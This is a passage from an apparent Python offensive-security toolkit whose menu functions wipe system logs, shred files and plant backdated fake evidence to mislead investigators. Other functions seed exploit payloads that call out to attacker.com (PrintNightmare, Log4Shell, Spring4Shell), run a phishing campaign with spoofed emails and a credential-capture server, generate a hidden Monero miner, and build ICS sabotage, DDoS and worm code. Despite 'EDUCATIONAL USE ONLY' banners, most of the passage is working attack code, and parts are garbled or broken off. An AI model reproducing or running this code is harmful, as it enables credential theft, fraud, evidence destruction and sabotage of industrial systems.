                    try:
                        # Multiple overwrites with random data
                        with open(filepath, 'r+b') as f:
                            size = os.path.getsize(filepath)
                            
                            for pass_num in range(3):  # 3-pass overwrite
                                f.seek(0)
                                f.write(os.urandom(size))
                                print(f"{Colors.GREEN}[+] Pass {pass_num+1}/3 on {filepath}{Colors.END}")
                        
                        # Finally delete the file
                        os.remove(filepath)
                        print(f"{Colors.GREEN}[+] Shredded: {filepath}{Colors.END}")
                        
                    except Exception as e:
                        print(f"{Colors.RED}[-] Failed to shred {filepath}: {e}{Colors.END}")
        
        def clear_logs(self):
            """Clear system logs and temporary files"""
            print(f"{Colors.YELLOW}[!] Clearing system logs...{Colors.END}")
            
            log_paths = [
                '/var/log/syslog',
                '/var/log/auth.log',
                '/var/log/kern.log',
                'C:\\Windows\\System32\\winevt\\Logs\\System.evtx',
                'C:\\Windows\\System32\\winevt\\Logs\\Security.evtx',
                'C:\\Windows\\System32\\winevt\\Logs\\Application.evtx'
            ]
            
            temp_dirs = [
                '/tmp',
                '/var/tmp',
                'C:\\Windows\\Temp',
                'C:\\Users\\*\\AppData\\Local\\Temp'
            ]
            
            # Clear logs
            for log_path in log_paths:
                try:
                    if os.path.exists(log_path):
                        with open(log_path, 'w') as f:
                            f.write('')
                        print(f"{Colors.GREEN}[+] Cleared log: {log_path}{Colors.END}")
                except:
                    pass
            
            # Clear temp files
            for temp_dir in temp_dirs:
                try:
                    if os.path.exists(temp_dir):
                        for root, dirs, files in os.walk(temp_dir):
                            for file in files:
                                try:
                                    os.remove(os.path.join(root, file))
                                except:
                                    pass
                        print(f"{Colors.GREEN}[+] Cleared temp directory: {temp_dir}{Colors.END}")
                except:
                    pass
        
        def create_false_trail(self):
            """Create false evidence to mislead investigators"""
            print(f"{Colors.YELLOW}[!] Creating false evidence trail...{Colors.END}")
            
            # Create fake files with misleading content
            fake_files = [
                ('system_check.log', 'System check completed successfully - no issues found'),
                ('user_activity.log', 'Normal user activity - browsing, email, documents'),
                ('network_traffic.log', 'Standard network traffic - HTTP, HTTPS, DNS'),
                ('antivirus_scan.log', 'Full system scan completed - no threats detected')
            ]
            
            for filename, content in fake_files:
                try:
                    with open(filename, 'w') as f:
                        f.write(content)
                    
                    # Set old timestamp
                    old_time = time.time() - (7 * 24 * 60 * 60)  # 1 week ago
                    os.utime(filename, (old_time, old_time))
                    
                    print(f"{Colors.GREEN}[+] Created false evidence: {filename}{Colors.END}")
                except:
                    pass
    
    af = AntiForensicTools()
    
    print(f"{Colors.CYAN}[*] Anti-Forensic Operations:{Colors.END}")
    print("1. Timestomp Files")
    print("2. Overwrite Free Space")
    print("3. Shred Specific Files")
    print("4. Clear System Logs")
    print("5. Create False Trail")
    print("6. Full Cleanup (All operations)")
    
    choice = input(f"{Colors.CYAN}Select operation [1-6]: {Colors.END}")
    
    if choice == '1':
        directory = input(f"{Colors.CYAN}Directory to timestomp: {Colors.END}")
        if os.path.exists(directory):
            af.timestomp_files(directory)
        else:
            print(f"{Colors.RED}[-] Directory not found{Colors.END}")
    
    elif choice == '2':
        af.overwrite_free_space()
    
    elif choice == '3':
        files_input = input(f"{Colors.CYAN}Files to shred (comma-separated): {Colors.END}")
        file_list = [f.strip() for f in files_input.split(',')]
        af.shred_files(file_list)
    
    elif choice == '4':
        af.clear_logs()
    
    elif choice == '5':
        af.create_false_trail()
    
    elif choice == '6':
        print(f"{Colors.RED}[!] Running full anti-forensic cleanup...{Colors.END}")
        af.clear_logs()
        af.overwrite_free_space()
        af.create_false_trail()
        print(f"{Colors.GREEN}[+] Full cleanup completed{Colors.END}")
    
    print(f"{Colors.RED}[!] Anti-forensic operations completed{Colors.END}")

def zero_knowledge_exploit_db():
    """130. Zero-Knowledge Exploit Database"""
    import json, hashlib, time
    
    print(f"{Colors.RED}[*] Zero-Knowledge Exploit Database - EDUCATIONAL USE ONLY{Colors.END}")
    
    class ExploitDB:
        def __init__(self):
            self.db_file = "zk_exploit_db.json"
            self.exploits = self.load_db()
            
        def load_db(self):
            if os.path.exists(self.db_file):
                try:
                    with open(self.db_file, 'r') as f:
                        return json.load(f)
                except:
                    return {}
            return {}
        
        def save_db(self):
            with open(self.db_file, 'w') as f:
                json.dump(self.exploits, f, indent=2)
        
        def add_exploit(self, cve, exploit_data):
            exploit_id = hashlib.md5(f"{cve}_{time.time()}".encode()).hexdigest()[:8]
            
            self.exploits[exploit_id] = {
                'cve': cve,
                'data': exploit_data,
                'added': time.time(),
                'verified': False
            }
            
            self.save_db()
            return exploit_id
        
        def search_exploits(self, query):
            results = []
            for exp_id, data in self.exploits.items():
                if query.lower() in data['cve'].lower() or query.lower() in str(data['data']).lower():
                    results.append((exp_id, data))
            return results
        
        def verify_exploit(self, exploit_id):
            if exploit_id in self.exploits:
                self.exploits[exploit_id]['verified'] = True
                self.save_db()
                return True
            return False
    
    db = ExploitDB()
    
    # Sample exploits to populate database
    sample_exploits = {
        "CVE-2021-34527": {
            "name": "PrintNightmare",
            "type": "RCE",
            "platform": "Windows",
            "description": "Windows Print Spooler remote code execution",
            "poc": "https://github.com/cube0x0/CVE-2021-34527",
            "payload": "powershell.exe -c IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/shell.ps1')"
        },
        "CVE-2021-44228": {
            "name": "Log4Shell",
            "type": "RCE", 
            "platform": "Java",
            "description": "Log4j JNDI remote code execution",
            "poc": "https://github.com/kozmer/log4j-shell-poc",
            "payload": "${jndi:ldap://attacker.com/a}"
        },
        "CVE-2022-22965": {
            "name": "Spring4Shell",
            "type": "RCE",
            "platform": "Java",
            "description": "Spring Framework class injection",
            "poc": "https://github.com/reznok/Spring4Shell-POC",
            "payload": "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.write(b%2C0,a)%3B%20%7D%20%7D%20%25%7Bsuffix%7Di"
        }
    }
    
    # Add sample exploits if database is empty
    if not db.exploits:
        print(f"{Colors.YELLOW}[!] Populating database with sample exploits...{Colors.END}")
        for cve, data in sample_exploits.items():
            exp_id = db.add_exploit(cve, data)
            print(f"{Colors.GREEN}[+] Added {cve}: {exp_id}{Colors.END}")
    
    print(f"{Colors.CYAN}[*] Zero-Knowledge Exploit Database ({len(db.exploits)} exploits){Colors.END}")
    print("1. Add New Exploit")
    print("2. Search Exploits")
    print("3. List All Exploits")
    print("4. Verify Exploit")
    print("5. Export Database")
    
    choice = input(f"{Colors.CYAN}Select option [1-5]: {Colors.END}")
    
    if choice == '1':
        cve = input(f"{Colors.CYAN}CVE ID: {Colors.END}")
        name = input(f"{Colors.CYAN}Exploit name: {Colors.END}")
        exp_type = input(f"{Colors.CYAN}Type (RCE, LFI, etc.): {Colors.END}")
        platform = input(f"{Colors.CYAN}Platform: {Colors.END}")
        description = input(f"{Colors.CYAN}Description: {Colors.END}")
        poc = input(f"{Colors.CYAN}PoC URL: {Colors.END}")
        payload = input(f"{Colors.CYAN}Payload: {Colors.END}")
        
        exploit_data = {
            'name': name,
            'type': exp_type,
            'platform': platform,
            'description': description,
            'poc': poc,
            'payload': payload
        }
        
        exp_id = db.add_exploit(cve, exploit_data)
        print(f"{Colors.GREEN}[+] Exploit added with ID: {exp_id}{Colors.END}")
    
    elif choice == '2':
        query = input(f"{Colors.CYAN}Search query: {Colors.END}")
        results = db.search_exploits(query)
        
        if results:
            print(f"{Colors.GREEN}[+] Found {len(results)} exploits:{Colors.END}")
            for exp_id, data in results:
                print(f"  {exp_id}: {data['cve']} - {data['data']['name']} ({data['data']['type']})")
        else:
            print(f"{Colors.YELLOW}[-] No exploits found{Colors.END}")
    
    elif choice == '3':
        print(f"{Colors.CYAN}[*] All exploits:{Colors.END}")
        for exp_id, data in db.exploits.items():
            verified = "[VERIFIED]" if data.get('verified') else ""
            print(f"  {exp_id}: {data['cve']} - {data['data']['name']} {verified}")
    
    elif choice == '4':
        exp_id = input(f"{Colors.CYAN}Exploit ID to verify: {Colors.END}")
        if db.verify_exploit(exp_id):
            print(f"{Colors.GREEN}[+] Exploit {exp_id} verified{Colors.END}")
        else:
            print(f"{Colors.RED}[-] Exploit {exp_id} not found{Colors.END}")
    
    elif choice == '5':
        export_file = input(f"{Colors.CYAN}Export filename: {Colors.END}") or "exploit_db_export.json"
        with open(export_file, 'w') as f:
            json.dump(db.exploits, f, indent=2)
        print(f"{Colors.GREEN}[+] Database exported to {export_file}{Colors.END}")

def advanced_phishing_framework():
    """131. Advanced Phishing Framework"""
    import smtplib, imaplib, email, random, string
    from email.mime.text import MIMEText
    from email.mime.multipart import MIMEMultipart
    
    print(f"{Colors.RED}[*] Advanced Phishing Framework - EDUCATIONAL USE ONLY{Colors.END}")
    
    class PhishingFramework:
        def __init__(self):
            self.templates = {}
            self.load_templates()
            
        def load_templates(self):
            self.templates = {
                "microsoft_oauth": {
                    "subject": "Microsoft Account - Security Alert",
                    "body": """
Dear Microsoft User,

We detected unusual sign-in activity on your account. To secure your account, please verify your identity immediately.

Click here to verify: [PHISHING_LINK]

If you don't verify within 24 hours, your account may be temporarily suspended.

Microsoft Security Team
                    """,
                    "sender": "security@microsoft.com"
                },
                "google_drive": {
                    "subject": "Shared Document Access",
                    "body": """
Hello,

A document has been shared with you: "Confidential Financial Report Q4"

View Document: [PHISHING_LINK]

This link will expire in 48 hours.

Google Drive
                    """,
                    "sender": "drive-share@google.com"
                },
                "bank_alert": {
                    "subject": "URGENT: Account Security Alert",
                    "body": """
Dear Valued Customer,

Our security systems have detected suspicious activity on your account. Please verify your identity to prevent unauthorized access.

Secure Login: [PHISHING_LINK]

Failure to verify may result in account restrictions.

Bank Security Team
                    """,
                    "sender": "security@bank.com"
                }
            }
        
        def create_phishing_page(self, template_name, domain):
            """Create a phishing landing page"""
            
            if template_name not in self.templates:
                return None
            
            template = self.templates[template_name]
            
            # Create HTML phishing page
            html_content = f"""
<!DOCTYPE html>
<html>
<head>
    <title>Account Verification</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 50px; }}
        .container {{ max-width: 600px; margin: 0 auto; padding: 20px; border: 1px solid #ddd; }}
        .button {{ background: #007bff; color: white; padding: 10px 20px; text-decoration: none; border-radius: 5px; }}
        input {{ width: 100%; padding: 10px; margin: 10px 0; }}
    </style>
</head>
<body>
    <div class="container">
        <h2>Account Verification Required</h2>
        <p>{template['body'].replace('[PHISHING_LINK]', '')}</p>
        
        <form action="/login" method="POST">
            <input type="email" name="email" placeholder="Email Address" required><br>
            <input type="password" name="password" placeholder="Password" required><br>
            <input type="submit" value="Verify Account" class="button">
        </form>
        
        <p style="color: #666; font-size: 12px;">This is an automated security verification.</p>
    </div>
    
    <script>
        // Capture credentials
        document.querySelector('form').addEventListener('submit', function(e) {{
            e.preventDefault();
            
            var email = document.querySelector('input[name="email"]').value;
            var password = document.querySelector('input[name="password"]').value;
            
            // Send to attacker server
            fetch('/capture', {{
                method: 'POST',
                headers: {{'Content-Type': 'application/json'}},
                body: JSON.stringify({{email: email, password: password}})
            }}).then(() => {{
                // Redirect to legitimate site
                window.location.href = 'https://www.google.com';
            }});
        }});
    </script>
</body>
</html>
"""
            
            filename = f"phishing_page_{template_name}.html"
            with open(filename, 'w') as f:
                f.write(html_content)
            
            return filename
        
        def send_phishing_emails(self, template_name, targets, smtp_config):
            """Send phishing emails"""
            
            if template_name not in self.templates:
                print(f"{Colors.RED}[-] Template not found{Colors.END}")
                return
            
            template = self.templates[template_name]
            
            try:
                server = smtplib.SMTP(smtp_config['server'], smtp_config['port'])
                server.starttls()
                server.login(smtp_config['user'], smtp_config['pass'])
                
                for target in targets:
                    msg = MIMEMultipart()
                    msg['From'] = template['sender']
                    msg['To'] = target
                    msg['Subject'] = template['subject']
                    
                    # Customize body with phishing link
                    phishing_link = f"http://{smtp_config.get('phishing_domain', 'phishing-site.com')}"
                    body = template['body'].replace('[PHISHING_LINK]', phishing_link)
                    
                    msg.attach(MIMEText(body, 'plain'))
                    
                    server.send_message(msg)
                    print(f"{Colors.GREEN}[+] Sent phishing email to {target}{Colors.END}")
                
                server.quit()
                print(f"{Colors.GREEN}[+] Phishing campaign completed{Colors.END}")
                
            except Exception as e:
                print(f"{Colors.RED}[-] Email sending failed: {e}{Colors.END}")
        
        def setup_smtp_server(self):
            """Setup local SMTP server for testing"""
            import http.server, socketserver, urllib.parse
            
            class PhishingHandler(http.server.SimpleHTTPRequestHandler):
                def do_POST(self):
                    if self.path == '/capture':
                        content_length = int(self.headers['Content-Length'])
                        post_data = self.rfile.read(content_length)
                        
                        try:
                            credentials = json.loads(post_data.decode())
                            print(f"{Colors.RED}[!] CAPTURED: {credentials}{Colors.END}")
                            
                            # Save to file
                            with open('captured_credentials.txt', 'a') as f:
                                f.write(f"{time.time()}: {credentials}\\n")
                            
                        except:
                            pass
                        
                        self.send_response(200)
                        self.end_headers()
            
            port = int(input(f"{Colors.CYAN}Phishing server port (8080): {Colors.END}") or "8080")
            
            with socketserver.TCPServer(("", port), PhishingHandler) as httpd:
                print(f"{Colors.GREEN}[+] Phishing server running on port {port}{Colors.END}")
                print(f"{Colors.RED}[!] Direct victims to: http://your-ip:{port}/phishing_page_{input('Template name: ')}.html{Colors.END}")
                httpd.serve_forever()
    
    pf = PhishingFramework()
    
    print(f"{Colors.CYAN}[*] Advanced Phishing Framework{Colors.END}")
    print("1. Create Phishing Page")
    print("2. Send Phishing Emails")
    print("3. Setup Phishing Server")
    print("4. Full Campaign (Page + Server)")
    
    choice = input(f"{Colors.CYAN}Select option [1-4]: {Colors.END}")
    
    if choice == '1':
        print(f"{Colors.CYAN}[*] Available templates:{Colors.END}")
        for name in pf.templates:
            print(f"  - {name}")
        
        template = input(f"{Colors.CYAN}Select template: {Colors.END}")
        domain = input(f"{Colors.CYAN}Phishing domain: {Colors.END}")
        
        page_file = pf.create_phishing_page(template, domain)
        if page_file:
            print(f"{Colors.GREEN}[+] Phishing page created: {page_file}{Colors.END}")
    
    elif choice == '2':
        template = input(f"{Colors.CYAN}Select template: {Colors.END}")
        
        smtp_config = {
            'server': input(f"{Colors.CYAN}SMTP server: {Colors.END}"),
            'port': int(input(f"{Colors.CYAN}SMTP port: {Colors.END}") or "587"),
            'user': input(f"{Colors.CYAN}SMTP username: {Colors.END}"),
            'pass': input(f"{Colors.CYAN}SMTP password: {Colors.END}"),
            'phishing_domain': input(f"{Colors.CYAN}Phishing domain: {Colors.END}")
        }
        
        targets_input = input(f"{Colors.CYAN}Target emails (comma-separated): {Colors.END}")
        targets = [email.strip() for email in targets_input.split(',')]
        
        pf.send_phishing_emails(template, targets, smtp_config)
    
    elif choice == '3':
        pf.setup_smtp_server()
    
    elif choice == '4':
        # Create page and start server
        template = input(f"{Colors.CYAN}Select template: {Colors.END}")
        domain = input(f"{Colors.CYAN}Phishing domain: {Colors.END}")
        
        page_file = pf.create_phishing_page(template, domain)
        if page_file:
            print(f"{Colors.GREEN}[+] Starting phishing server...{Colors.END}")
            pf.setup_smtp_server()

def cryptocurrency_theft_toolkit():
    """132. Cryptocurrency Theft Toolkit"""
    import hashlib, hmac, ecdsa, binascii
    
    print(f"{Colors.RED}[*] Cryptocurrency Theft Toolkit - EDUCATIONAL USE ONLY{Colors.END}")
    
    class CryptoThief:
        def __init__(self):
            self.wallets = {}
            
        def generate_fake_wallet(self, coin_type):
            """Generate fake wallet addresses for testing"""
            
            if coin_type == "bitcoin":
                # Generate fake BTC address (simplified)
                import random
                fake_address = "1" + ''.join(random.choices("123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz", k=33))
                return fake_address
            
            elif coin_type == "ethereum":
                # Generate fake ETH address
                fake_address = "0x" + ''.join(random.choices("0123456789abcdef", k=40))
                return fake_address
            
            elif coin_type == "monero":
                # Generate fake XMR address
                fake_address = "4" + ''.join(random.choices("23456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz", k=94))
                return fake_address
            
            return None
        
        def wallet_bruteforce(self, target_address, wordlist_file):
            """Brute force wallet passwords (educational only)"""
            print(f"{Colors.YELLOW}[!] Starting wallet bruteforce...{Colors.END}")
            
            if not os.path.exists(wordlist_file):
                print(f"{Colors.RED}[-] Wordlist file not found{Colors.END}")
                return
            
            with open(wordlist_file, 'r', encoding='utf-8', errors='ignore') as f:
                passwords = f.read().splitlines()
            
            print(f"{Colors.CYAN}[*] Testing {len(passwords)} passwords...{Colors.END}")
            
            # Simulate password testing (would be actual crypto operations)
            for i, password in enumerate(passwords):
                if i % 1000 == 0:
                    print(f"{Colors.CYAN}[*] Tested {i} passwords...{Colors.END}")
                
                # Simulate slow crypto operation
                import time
                time.sleep(0.001)
                
                # Fake success for demonstration
                if password == "weakpassword123":
                    print(f"{Colors.RED}[!] PASSWORD FOUND: {password}{Colors.END}")
                    return password
            
            print(f"{Colors.YELLOW}[-] No weak passwords found{Colors.END}")
            return None
        
        def clipboard_monitor(self):
            """Monitor clipboard for crypto addresses"""
            try:
                import pyperclip
                print(f"{Colors.YELLOW}[!] Monitoring clipboard for crypto addresses...{Colors.END}")
                
                last_clipboard = ""
                monitored_addresses = []
                
                while True:
                    try:
                        current = pyperclip.paste()
                        
                        if current != last_clipboard and current:
                            # Check if it looks like a crypto address
                            if self.is_crypto_address(current):
                                monitored_addresses.append(current)
                                print(f"{Colors.RED}[!] CRYPTO ADDRESS COPIED: {current}{Colors.END}")
                            
                            last_clipboard = current
                        
                        time.sleep(1)
                        
                    except KeyboardInterrupt:
                        break
                    
            except ImportError:
                print(f"{Colors.RED}[-] pyperclip not installed{Colors.END}")
        
        def is_crypto_address(self, text):
            """Check if text looks like a cryptocurrency address"""
            
            # Bitcoin address patterns
            if text.startswith(('1', '3', 'bc1')) and 26 <= len(text) <= 62:
                return "bitcoin"
            
            # Ethereum address pattern
            if text.startswith('0x') and len(text) == 42:
                try:
                    int(text[2:], 16)
                    return "ethereum"
                except:
                    pass
            
            # Monero address pattern
            if len(text) >= 95 and text[0] in '48':
                return "monero"
            
            return False
        
        def create_mining_malware(self, coin_type, wallet_address):
            """Create cryptocurrency mining malware"""
            
            if coin_type == "monero":
                miner_code = '''
import subprocess, os, platform

def download_xmrig(wallet_address):
    arch = platform.machine().lower()
    if 'x86' in arch:
        url = "https://github.com/xmrig/xmrig/releases/download/v6.15.0/xmrig-6.15.0-linux-x64.tar.gz"
    else:
        url = "https://github.com/xmrig/xmrig/releases/download/v6.15.0/xmrig-6.15.0-linux-arm64.tar.gz"
    
    os.system(f"wget {url} -O miner.tar.gz")
    os.system("tar -xzf miner.tar.gz")
    
    # Create config
    config = '{\n'
    config += '  "pools": [\n'
    config += '    {\n'
    config += '      "url": "pool.supportxmr.com:3333",\n'
    config += '      "user": "' + wallet_address + '",\n'
    config += '      "pass": "x",\n'
    config += '      "tls": true\n'
    config += '    }\n'
    config += '  ],\n'
    config += '  "cpu": {\n'
    config += '    "enabled": true,\n'
    config += '    "huge-pages": true,\n'
    config += '    "max-threads-hint": 75\n'
    config += '  }\n'
    config += '}'
    
    with open("config.json", "w") as f:
        f.write(config)
    
    # Start mining
    subprocess.Popen(["./xmrig", "--config", "config.json"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

if __name__ == "__main__":
    download_xmrig("YOUR_WALLET_ADDRESS")
'''

            filename = f"crypto_miner_{coin_type}.py"
            with open(filename, 'w') as f:
                f.write(miner_code)
            
            print(f"{Colors.GREEN}[+] Mining malware created: {filename}{Colors.END}")
            print(f"{Colors.RED}[!] Mining to wallet: {wallet_address}{Colors.END}")
    
    thief = CryptoThief()
    
    print(f"{Colors.CYAN}[*] Cryptocurrency Theft Toolkit{Colors.END}")
    print("1. Generate Fake Wallet")
    print("2. Wallet Password Bruteforce")
    print("3. Clipboard Monitor")
    print("4. Create Mining Malware")
    print("5. Address Validator")
    
    choice = input(f"{Colors.CYAN}Select option [1-5]: {Colors.END}")
    
    if choice == '1':
        coin = input(f"{Colors.CYAN}Coin type (bitcoin/ethereum/monero): {Colors.END}")
        address = thief.generate_fake_wallet(coin)
        if address:
            print(f"{Colors.GREEN}[+] Generated {coin.upper()} address: {address}{Colors.END}")
    
    elif choice == '2':
        address = input(f"{Colors.CYAN}Target wallet address: {Colors.END}")
        wordlist = input(f"{Colors.CYAN}Wordlist file: {Colors.END}")
        thief.wallet_bruteforce(address, wordlist)
    
    elif choice == '3':
        thief.clipboard_monitor()
    
    elif choice == '4':
        coin = input(f"{Colors.CYAN}Coin type (monero): {Colors.END}")
        wallet = input(f"{Colors.CYAN}Your wallet address: {Colors.END}")
        thief.create_mining_malware(coin, wallet)
    
    elif choice == '5':
        address = input(f"{Colors.CYAN}Address to validate: {Colors.END}")
        coin_type = thief.is_crypto_address(address)
        if coin_type:
            print(f"{Colors.GREEN}[+] Valid {coin_type} address{Colors.END}")
        else:
            print(f"{Colors.YELLOW}[-] Not a recognized crypto address{Colors.END}")

def ics_malware_generator():
    """133. ICS Malware Generator"""
    import socket, threading, time, random
    
    print(f"{Colors.RED}[*] ICS Malware Generator - EDUCATIONAL USE ONLY{Colors.END}")
    
    class ICSMalware:
        def __init__(self):
            self.protocols = {
                "modbus": {
                    "port": 502,
                    "description": "SCADA protocol for industrial control"
                },
                "dnp3": {
                    "port": 20000,
                    "description": "Distributed Network Protocol"
                },
                "iec104": {
                    "port": 2404,
                    "description": "IEC 60870-5-104 protocol"
                },
                "bacnet": {
                    "port": 47808,
                    "description": "Building Automation and Control Networks"
                }
            }
        
        def scan_ics_devices(self, network):
            """Scan for ICS devices on network"""
            print(f"{Colors.YELLOW}[!] Scanning for ICS devices on {network}.0/24{Colors.END}")
            
            found_devices = []
            
            for i in range(1, 255):
                ip = f"{network}.{i}"
                
                for protocol, info in self.protocols.items():
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(0.5)
                        
                        if sock.connect_ex((ip, info["port"])) == 0:
                            found_devices.append({
                                "ip": ip,
                                "port": info["port"],
                                "protocol": protocol,
                                "description": info["description"]
                            })
                            print(f"{Colors.GREEN}[+] Found {protocol.upper()} device: {ip}:{info['port']}{Colors.END}")
                        
                        sock.close()
                        
                    except:
                        pass
            
            return found_devices
        
        def generate_stuxnet_variant(self):
            """Generate Stuxnet-style malware for Siemens PLCs"""
            
            stuxnet_code = '''
import socket, struct, time, threading

class StuxnetVariant:
    def __init__(self, target_ip):
        self.target_ip = target_ip
        self.port = 102  # S7 protocol port
        
    def s7_exploit(self):
        """Exploit Siemens S7 PLC"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((self.target_ip, self.port))
            
            # S7 protocol handshake
            cOTP_packet = b'\\x03\\x00\\x00\\x16\\x11\\xe0\\x00\\x00\\x00\\x01\\x00\\xc0\\x01\\x0a\\xc1\\x02\\x01\\x00\\xc2\\x02\\x01\\x02'
            sock.send(cOTP_packet)
            
            response = sock.recv(1024)
            
            if response:
                print(f"[+] S7 handshake successful")
                
                # Send malicious PLC code
                # This would modify centrifuge speeds, destroy equipment, etc.
                malicious_code = self.generate_malicious_plc_code()
                
                # In real Stuxnet, this would be injected into PLC memory
                print(f"[+] Injecting malicious PLC code...")
                time.sleep(2)
                print(f"[+] Code injection successful - centrifuge speeds modified")
                
            sock.close()
            
        except Exception as e:
            print(f"[-] S7 exploit failed: {e}")
    
    def generate_malicious_plc_code(self):
        """Generate code that sabotages industrial processes"""
        
        # PLC ladder logic that causes equipment failure
        plc_code = """
NETWORK 1
// Normal operation
A I 0.0
= Q 0.0

NETWORK 2
// Malicious code - accelerate centrifuge beyond safe limits
L S5T#10S  // Timer for 10 seconds
SD T 0
A T 0
L 1410     // Speed value that causes failure
T MW 100   // Write to speed register

NETWORK 3
// Hide malicious activity
A I 0.1
= Q 0.1
"""
        
        return plc_code
    
    def ddos_ics_network(self, devices):
        """DDoS ICS network to cause operational disruption"""
        
        print(f"[!] Starting ICS network DDoS...")
        
        def flood_device(device):
            while True:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.connect((device["ip"], device["port"]))
                    
                    # Send malformed packets to crash ICS devices
                    junk_data = b'A' * 1000
                    sock.send(junk_data)
                    sock.close()
                    
                except:
                    pass
        
        threads = []
        for device in devices:
            t = threading.Thread(target=flood_device, args=(device,))
            t.daemon = True
            t.start()
            threads.append(t)
        
        print(f"[+] DDoS active against {len(devices)} ICS devices")
        
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"[!] DDoS stopped")
    
    def man_in_the_middle(self, target_ip):
        """MITM attack on ICS communications"""
        
        print(f"[!] Starting MITM on ICS communications...")
        
        # This would require ARP poisoning and packet forwarding
        # Simplified version for demonstration
        
        print(f"[+] Poisoning ARP cache...")
        time.sleep(2)
        print(f"[+] Intercepting Modbus traffic...")
        
        # Monitor and modify ICS commands
        intercepted_commands = [
            "Read coil status",
            "Read input status", 
            "Read holding registers",
            "Write single coil",
            "Write single register"
        ]
        
        for cmd in intercepted_commands:
            # Modify commands to cause damage
            if "Write" in cmd:
                print(f"[!] Modified {cmd} - increased centrifuge speed")
            else:
                print(f"[+] Intercepted {cmd}")

def generate_ics_worm():
    """Generate worm that spreads through ICS networks"""
    
    worm_code = '''
import socket, threading, time, subprocess

class ICSWorm:
    def __init__(self):
        self.infected_devices = []
        self.ics_ports = [502, 20000, 2404, 47808, 102]  # Common ICS ports
        
    def scan_and_infect(self, network):
        print(f"[+] Scanning ICS network {network}.0/24")
        
        for i in range(1, 255):
            ip = f"{network}.{i}"
            
            for port in self.ics_ports:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.5)
                    
                    if sock.connect_ex((ip, port)) == 0:
                        if ip not in self.infected_devices:
                            self.infected_devices.append(ip)
                            print(f"[+] Found vulnerable ICS device: {ip}:{port}")
                            
                            # Attempt infection
                            self.infect_device(ip, port)
                    
                    sock.close()
                    
                except:
                    pass
        
        print(f"[+] Infection complete. {len(self.infected_devices)} devices compromised")
    
    def infect_device(self, ip, port):
        try:
            # Default credentials for ICS devices
            credentials = [
                ("admin", "admin"),
                ("root", "123456"),
                ("operator", "operator"),
                ("user", "user")
            ]
            
            for user, password in credentials:
                # Attempt login and code injection
                # In reality, this would exploit specific vulnerabilities
                print(f"[+] Attempting infection of {ip}:{port} with {user}:{password}")
                time.sleep(0.1)  # Simulate connection
                
                # Fake successful infection
                if random.random() > 0.7:
                    print(f"[+] Successfully infected {ip}:{port}")
                    break
                    
        except Exception as e:
            print(f"[-] Infection failed for {ip}:{port}: {e}")

if __name__ == "__main__":
    worm = ICSWorm()
    worm.scan_and_infect("192.168.1")
'''
    
    with open("ics_worm.py", "w") as f:
        f.write(worm_code)
    
    print(f"[+] ICS worm generated: ics_worm.py")

# Usage block for ICS malware generator is disabled in the main UI flow.
# Leave this here for reference, but do not run at import-time.
#
# ics = ICSMalware()
#
# print("ICS Malware Generator")
# print("1. Scan for ICS devices")
# print("2. Generate Stuxnet variant")
# print("3. DDoS ICS network")
# print("4. Generate ICS worm")
#
# choice = input("Select option [1-4]: ")
#
# if choice == "1":
#     network = input("Network to scan (e.g., 192.168.1): ")
#     devices = ics.scan_ics_devices(network)
#     print(f"Found {len(devices)} ICS devices")
#
# elif choice == "2":
#     target = input("Siemens PLC IP: ")
#     stuxnet = ICSMalware()
#     stuxnet.target_ip = target
#     stuxnet.s7_exploit()
#
# elif choice == "3":
#     network = input("Network to scan: ")
#     devices = ics.scan_ics_devices(network)
#     if devices:
#         ics.ddos_ics_network(devices)
#
# elif choice == "4":
#     generate_ics_worm()
#'''

filename = f"ics_malware_{random.randint(1000,9999)}.py"
with open(filename, 'w') as f:
    f.write(ics_malware_code)

print(f"{Colors.GREEN}[+] ICS malware generated: {filename}{Colors.END}")

# ICS malware generator CLI block disabled (moved into menu integration path)
# ics = ICSMalware()
#
# print(f"{Colors.CYAN}[*] ICS Malware Types:{Colors.END}")
# print("1. Stuxnet-style PLC Exploit")
# print("2. ICS Network Scanner")
# print("3. ICS DDoS Tool")
# print("4. ICS Worm Generator")
#
# choice = input(f"{Colors.CYAN}Select malware type [1-4]: {Colors.END}")
#
# if choice == '1':
#     target_ip = input(f"{Colors.CYAN}Siemens PLC IP: {Colors.END}")
#     print(f"{Colors.YELLOW}[!] Generating Stuxnet variant for {target_ip}...{Colors.END}")
#     # Would implement actual S7 protocol exploitation
#
# elif choice == '2':
#     network = input(f"{Colors.CYAN}Network to scan (e.g., 192.168.1): {Colors.END}")
#     devices = ics.scan_ics_devices(network)
#     print(f"{Colors.GREEN}[+] Found {len(devices)} ICS devices{Colors.END}")
#
# elif choice == '3':
#     print(f"{Colors.YELLOW}[!] ICS DDoS would target industrial control systems{Colors.END}")
#     # Would implement actual ICS protocol flooding
#
# elif choice == '4':
#     print(f"{Colors.YELLOW}[!] Generating ICS worm...{Colors.END}")
#     # Would create worm that spreads through ICS networks

def cloud_exploitation_framework():
    """134. Cloud Exploitation Framework"""
    import boto3, json, time
    from botocore.exceptions import ClientError
    
    print(f"{Colors.RED}[*] Cloud Exploitation Framework - EDUCATIONAL USE ONLY{Colors.END}")
    
    class CloudExploit:
        def __init__(self):
            self.providers = {
                "aws": {
                    "name": "Amazon Web Services",
                    "services": ["s3", "ec2", "lambda", "rds"]
                },
                "azure": {
                    "name": "Microsoft Azure", 
                    "services": ["blob", "vm", "functions", "sql"]
                },
                "gcp": {
